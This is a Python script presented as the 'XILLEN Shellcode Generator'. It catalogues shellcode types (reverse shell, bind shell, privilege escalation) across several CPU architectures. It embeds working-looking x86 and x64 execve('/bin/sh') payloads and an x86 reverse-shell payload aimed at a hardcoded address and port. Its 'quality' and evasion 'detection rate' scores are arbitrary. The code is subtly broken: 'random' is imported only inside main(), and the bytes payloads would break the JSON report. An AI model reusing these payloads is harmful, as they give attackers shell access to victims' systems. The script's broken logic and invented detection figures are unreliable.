#!/usr/bin/env python3

import os
import sys
import time
import subprocess
import platform
import json
import struct
from pathlib import Path

class ShellcodeGenerator:
    def __init__(self):
        self.shellcodes = []
        self.architectures = []
        self.encoders = []
        
    def analyze_target_architectures(self):
        print("[+] Analyzing target architectures...")
        
        architectures = [
            {"name": "x86", "endianness": "little", "register_size": 32, "shellcode_size": 64},
            {"name": "x64", "endianness": "little", "register_size": 64, "shellcode_size": 128},
            {"name": "ARM", "endianness": "little", "register_size": 32, "shellcode_size": 96},
            {"name": "ARM64", "endianness": "little", "register_size": 64, "shellcode_size": 160},
            {"name": "MIPS", "endianness": "big", "register_size": 32, "shellcode_size": 80}
        ]
        
        for arch in architectures:
            self.architectures.append(arch)
            print(f"    [+] Architecture: {arch['name']} ({arch['register_size']}bit)")
            
    def generate_shellcode_templates(self):
        print("[+] Generating shellcode templates...")
        
        shellcode_types = [
            {
                "name": "Reverse Shell",
                "description": "Establishes reverse connection to attacker",
                "complexity": "MEDIUM",
                "size_range": (80, 200)
            },
            {
                "name": "Bind Shell",
                "description": "Opens listening port for attacker connection",
                "complexity": "MEDIUM",
                "size_range": (100, 250)
            },
            {
                "name": "Command Execution",
                "description": "Executes system commands",
                "complexity": "EASY",
                "size_range": (40, 120)
            },
            {
                "name": "File Download",
                "description": "Downloads file from remote server",
                "complexity": "HARD",
                "size_range": (150, 300)
            },
            {
                "name": "Privilege Escalation",
                "description": "Attempts to gain elevated privileges",
                "complexity": "HARD",
                "size_range": (200, 400)
            }
        ]
        
        for shellcode_type in shellcode_types:
            for arch in self.architectures:
                shellcode = self.create_shellcode(shellcode_type, arch)
                self.shellcodes.append(shellcode)
                
        print(f"    [+] Generated {len(self.shellcodes)} shellcode templates")
        
    def create_shellcode(self, shellcode_type, architecture):
        shellcode = {
            "type": shellcode_type["name"],
            "architecture": architecture["name"],
            "description": shellcode_type["description"],
            "complexity": shellcode_type["complexity"],
            "size": architecture["shellcode_size"],
            "endianness": architecture["endianness"],
            "register_size": architecture["register_size"],
            "payload": self.generate_payload(shellcode_type["name"], architecture["name"]),
            "encoder": self.select_encoder(architecture["name"])
        }
        
        return shellcode
        
    def generate_payload(self, shellcode_type, architecture):
        if shellcode_type == "Command Execution":
            if architecture == "x86":
                return b"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\xb0\x0b\xcd\x80"
            elif architecture == "x64":
                return b"\x48\x31\xc0\x48\x31\xd2\x48\xbb\x2f\x2f\x62\x69\x6e\x2f\x73\x68\x53\x48\x89\xe7\x50\x57\x48\x89\xe6\xb0\x3b\x0f\x05"
            else:
                return b"\x90" * 64
        elif shellcode_type == "Reverse Shell":
            if architecture == "x86":
                return b"\x31\xc0\x31\xdb\x31\xc9\x31\xd2\xb0\x66\xb3\x01\x51\x6a\x01\x6a\x02\x89\xe1\xcd\x80\x89\xc6\xb0\x66\xb3\x03\x68\x7f\x01\x01\x01\x66\x68\x13\x37\x66\x6a\x02\x89\xe1\x6a\x10\x51\x56\x89\xe1\xcd\x80\x31\xc9\xb1\x02\xb0\x3f\xcd\x80\x49\x79\xf9\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\xb0\x0b\xcd\x80"
            else:
                return b"\x90" * 128
        else:
            return b"\x90" * 64
            
    def select_encoder(self, architecture):
        encoders = ["XOR", "ROT13", "Base64", "Custom"]
        return random.choice(encoders)
        
    def analyze_shellcode_quality(self):
        print("[+] Analyzing shellcode quality...")
        
        for shellcode in self.shellcodes:
            shellcode["quality_score"] = self.calculate_quality_score(shellcode)
            shellcode["detection_rate"] = self.estimate_detection_rate(shellcode)
            
    def calculate_quality_score(self, shellcode):
        score = 100
        
        if shellcode["complexity"] == "HARD":
            score += 20
        elif shellcode["complexity"] == "MEDIUM":
            score += 10
            
        if shellcode["size"] < 100:
            score += 15
        elif shellcode["size"] < 200:
            score += 10
            
        if shellcode["encoder"] != "None":
            score += 25
            
        return min(score, 100)
        
    def estimate_detection_rate(self, shellcode):
        base_rate = 30
        
        if shellcode["encoder"] == "XOR":
            base_rate -= 20
        elif shellcode["encoder"] == "Custom":
            base_rate -= 30
            
        if shellcode["size"] < 100:
            base_rate -= 10
            
        return max(base_rate, 5)
        
    def generate_shellcode_report(self):
        print("\n===============================================")
        print("    Shellcode Generator Report")
        print("===============================================")
        
        print(f"Architectures supported: {len(self.architectures)}")
        print(f"Shellcode templates: {len(self.shellcodes)}")
        
        if self.architectures:
            print("\nSupported Architectures:")
            for arch in self.architectures:
                print(f"Architecture: {arch['name']}")
                print(f"   Register Size: {arch['register_size']} bits")
                print(f"   Endianness: {arch['endianness']}")
                print(f"   Shellcode Size: {arch['shellcode_size']} bytes")
                print()
                
        if self.shellcodes:
            print("\nGenerated Shellcodes:")
            for shellcode in self.shellcodes:
                print(f"Type: {shellcode['type']}")
                print(f"   Architecture: {shellcode['architecture']}")
                print(f"   Complexity: {shellcode['complexity']}")
                print(f"   Size: {shellcode['size']} bytes")
                print(f"   Quality Score: {shellcode.get('quality_score', 'N/A')}/100")
                print(f"   Detection Rate: {shellcode.get('detection_rate', 'N/A')}%")
                print(f"   Encoder: {shellcode['encoder']}")
                print()
                
        self.save_report()
        
    def save_report(self):
        report_file = "shellcode_generator_report.json"
        
        report_data = {
            "timestamp": time.strftime("%Y-%m-%d %H:%M:%S"),
            "author": "@Bengamin_Button",
            "team": "@XillenAdapter",
            "platform": platform.system(),
            "architectures": self.architectures,
            "shellcodes": self.shellcodes,
            "summary": {
                "total_architectures": len(self.architectures),
                "total_shellcodes": len(self.shellcodes)
            }
        }
        
        try:
            with open(report_file, 'w') as f:
                json.dump(report_data, f, indent=2)
            print(f"[+] Report saved to: {report_file}")
        except Exception as e:
            print(f"[-] Error saving report: {e}")
            
    def run_shellcode_generation(self):
        print("===============================================")
        print("    XILLEN Shellcode Generator")
        print("    Генерация shellcode")
        print("===============================================")
        print("Author: @Bengamin_Button")
        print("Team: @XillenAdapter")
        print()
        
        self.analyze_target_architectures()
        print()
        
        self.generate_shellcode_templates()
        print()
        
        self.analyze_shellcode_quality()
        print()
        
        self.generate_shellcode_report()

def main():
    import random
    generator = ShellcodeGenerator()
    generator.run_shellcode_generation()

if __name__ == "__main__":
    main()
